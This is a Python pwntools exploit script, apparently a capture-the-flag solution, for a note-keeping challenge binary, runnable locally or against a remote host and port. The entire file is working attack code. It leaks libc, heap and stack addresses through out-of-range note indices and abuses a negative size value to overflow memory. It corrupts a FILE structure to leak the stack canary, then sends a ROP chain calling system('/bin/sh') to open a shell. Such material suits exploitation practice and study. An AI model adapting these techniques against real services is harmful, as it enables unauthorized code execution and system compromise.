from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def write_note(idx, size, msg):
    sla(b'Your choice: ', b'1')
    sla(b'Index: ', str(idx).encode())
    sla(b'Size: ', str(size).encode())
    sa(b'Your message: ', msg)

def read_note(idx):
    sla(b'Your choice: ', b'2')
    sla(b'Index: ', str(idx).encode())

def write_file(idx):
    sla(b'Your choice: ', b'3')
    sla(b'Index: ', str(idx).encode())

def write_idx(idx, msg, after = b''):
    payload = b'\x00' * (0x20 - len(msg)) + msg
    payload += p(idx, 32)
    payload += after + b'\n'
    write_note(0, -2147483648, payload)

def main():
    read_note(0x12)
    chall.recvuntil(b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00')
    libc.address = int.from_bytes(chall.recvline()[:-1], 'little') - 0x2044e0
    log.info(f'Libc base: {hex(libc.address)}')
    read_note(0x13)
    chall.recvuntil(b'\x03\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00')
    heap_leak = int.from_bytes(chall.recv(8), 'little')
    log.info(f"Heap leak: {hex(heap_leak)}")
    write_note(0, 0x7, b'A' * 5 + b'\n')
    read_note(0)
    chall.recvuntil(b'AAAAA\x00\x00\x00')
    stack_leak = int.from_bytes(chall.recv(8), 'little')
    log.info(f'Stack leak: {hex(stack_leak)}')
    canary_addr = libc.address - 0x2898
    log.info(f'Canary addr: {hex(canary_addr)}')
    write_note(0xf, 0x20, b'\x00' * 0x8 + p(0x101) + p(0x00000000fbad2887)[:-1] + b'\n')
    write_idx(0x13, p(1) + p(0) * 2 + p(heap_leak))
    payload = p(canary_addr - 0x10) + p(0) + p(canary_addr - 0x10) + p(canary_addr + 0x20)
    write_idx(0x10, payload)
    write_idx(0x11, b'\x00' * 0x20)
    write_file(0)
    chall.recvuntil(b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00')
    canary = int.from_bytes(chall.recv(8), 'little')
    log.info(f"Canary: {hex(canary)}")
    payload = b'\x00' * 0x28 + p(canary) + p(heap_leak)
    pop_rdi = libc.address + 0x10f78b
    payload += p(pop_rdi) + p(next(libc.search(b'/bin/sh\x00'))) + p(pop_rdi + 1) + p(libc.sym['system'])
    pause()
    write_note(0, -2147483648, payload + b'\n')
    check()

if __name__ == "__main__":
    main()
